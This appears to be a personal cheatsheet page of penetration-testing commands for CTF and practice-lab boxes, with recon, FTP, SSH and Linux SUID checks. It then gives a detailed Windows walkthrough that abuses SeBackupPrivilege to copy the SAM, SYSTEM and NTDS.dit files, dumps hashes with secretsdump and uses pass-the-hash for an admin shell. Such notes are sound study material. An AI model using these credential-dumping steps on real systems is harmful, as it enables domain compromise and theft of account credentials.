---
title: Cheatsheet
nav_order: 5
---

# Cheatsheet
{: .no_toc }

Commands I keep reaching for. Grows as I do more boxes.

<details open markdown="block">
<summary>Contents</summary>
{: .text-delta }
1. TOC
{:toc}
</details>

---

{: .warning }
> These are for machines you're authorised to test — practice labs, or systems you own. Nothing here belongs on a network you don't have permission to touch.

## Recon

```bash
export TARGET=192.168.x.x

# Full TCP port scan, then re-scan the open ports in depth
nmap -p- -sT -T4 -v --open $TARGET
nmap -p 21,61000 -sC -sV $TARGET
```

## FTP

```bash
ftp $TARGET            # try user "anonymous", blank password
# inside ftp: ls -la, then: get <file>
```

## SSH

```bash
chmod 600 id_rsa                       # SSH rejects a world-readable key
ssh -i id_rsa user@$TARGET -p <port>   # remember non-standard ports
```

## Linux privilege escalation

```bash
sudo -l                                   # what can I run as root?
find / -user root -perm /4000 2>/dev/null # SUID binaries
# look up anything unusual on https://gtfobins.github.io/
```

{: .tip }
> Whenever an unusual binary shows up as SUID or in `sudo -l`, check GTFOBins before anything else. It's the fastest path on a lot of easy and medium Linux boxes.

## Windows privilege escalation — SeBackupPrivilege

`SeBackupPrivilege` lets an account read *any* file on the system, bypassing ACLs, so the OS can back it up. If a user holds it (check with `whoami /priv`), that read-anything power is enough to copy the files Windows normally keeps locked — the password hives — and crack or pass the hashes they contain. Classic on Windows boxes where you land as a service or backup-operator account that isn't a full admin.

{: .warning }
> Authorised targets only — practice labs or systems you own. Dumping credential stores on anything else is a crime, not a cheatsheet entry.

**Enable the privilege** (upload the helper DLLs first, e.g. via `evil-winrm`'s `upload`):

```powershell
# On the target (PowerShell)
Import-Module .\SeBackupPrivilegeCmdLets.dll
Import-Module .\SeBackupPrivilegeUtils.dll

Set-SeBackupPrivilege      # turn it on for this session
Get-SeBackupPrivilege      # confirm it's enabled
```

### Method A — local SAM + SYSTEM (standalone / workstation)

```powershell
# Copy the locked hives out using the backup privilege
Copy-FileSeBackupPrivilege C:\Windows\System32\config\SAM    C:\Users\Public\SAM
Copy-FileSeBackupPrivilege C:\Windows\System32\config\SYSTEM C:\Users\Public\SYSTEM
```

```bash
# Pull them back (evil-winrm: download SAM / download SYSTEM), then on Kali:
impacket-secretsdump -sam SAM -system SYSTEM LOCAL
```

That yields the local account hashes, including the local Administrator.

### Method B — NTDS.dit via diskshadow (domain controller)

On a DC the goods are in `NTDS.dit`, which is locked while AD is running. A Volume Shadow Copy gives you a readable snapshot to copy from.

```text
# shadow.txt (feed this to diskshadow)
set context persistent nowriters
add volume c: alias pwn
create
expose %pwn% z:
```

```powershell
diskshadow /s C:\Users\Public\shadow.txt       # mounts the snapshot as Z:

Copy-FileSeBackupPrivilege z:\Windows\NTDS\ntds.dit            C:\Users\Public\ntds.dit
Copy-FileSeBackupPrivilege z:\Windows\System32\config\SYSTEM   C:\Users\Public\SYSTEM
```

```bash
# Download both, then on Kali dump the whole domain's hashes:
impacket-secretsdump -ntds ntds.dit -system SYSTEM LOCAL
```

### Pass-the-hash to a shell

No cracking needed — authenticate with the NTLM hash directly:

```bash
evil-winrm -u Administrator -H <NTLM_hash> -i <IP>
```

{: .tip }
> `whoami /priv` is the first thing to run on any Windows foothold. `SeBackupPrivilege`, `SeRestorePrivilege`, `SeTakeOwnershipPrivilege` and `SeImpersonatePrivilege` are all direct roads to SYSTEM — most of them documented on [LOLBAS](https://lolbas-project.github.io/) and the [Priv2Admin](https://github.com/gtworek/Priv2Admin) list.

## Flags

```bash
cat local.txt   # user flag, usually in the home directory
cat proof.txt   # root flag (PG); HTB calls it root.txt
```
